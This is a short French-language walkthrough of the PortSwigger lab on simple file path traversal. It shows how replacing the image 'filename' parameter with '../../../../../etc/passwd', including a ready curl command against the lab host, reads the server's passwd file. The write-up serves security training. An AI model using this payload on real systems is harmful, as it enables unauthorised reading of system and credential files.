---
icon: folder-tree
---

# Path traversal – Cas simple

### File path traversal, simple case

{% embed url="https://portswigger.net/web-security/file-path-traversal/lab-simple" %}

Ce laboratoire présente une vulnérabilité de _path traversal_ lors de l’affichage des images de produits.\
Pour le résoudre, il suffit d’accéder au contenu du fichier **/etc/passwd**.

On constate que les images sont chargées via un paramètre **filename** :

```bash
/image?filename=53.jpg
```

<figure><img src="../../.gitbook/assets/image (249).png" alt=""><figcaption></figcaption></figure>

En remplaçant ce nom de fichier par une séquence permettant de remonter dans l’arborescence, on peut cibler des fichiers système :

```bash
/image?filename=../../../../../etc/passwd
```

Exemple avec **curl** :

{% code overflow="wrap" %}
```bash
curl 'https://0ae100b3030baaee8586042900fd00e8.web-security-academy.net/image?filename=../../../../../etc/passwd'
```
{% endcode %}

Ce payload permet d'afficher le contenu du fichier _passwd_, validant ainsi le laboratoire.

<figure><img src="../../.gitbook/assets/image (250).png" alt=""><figcaption></figcaption></figure>
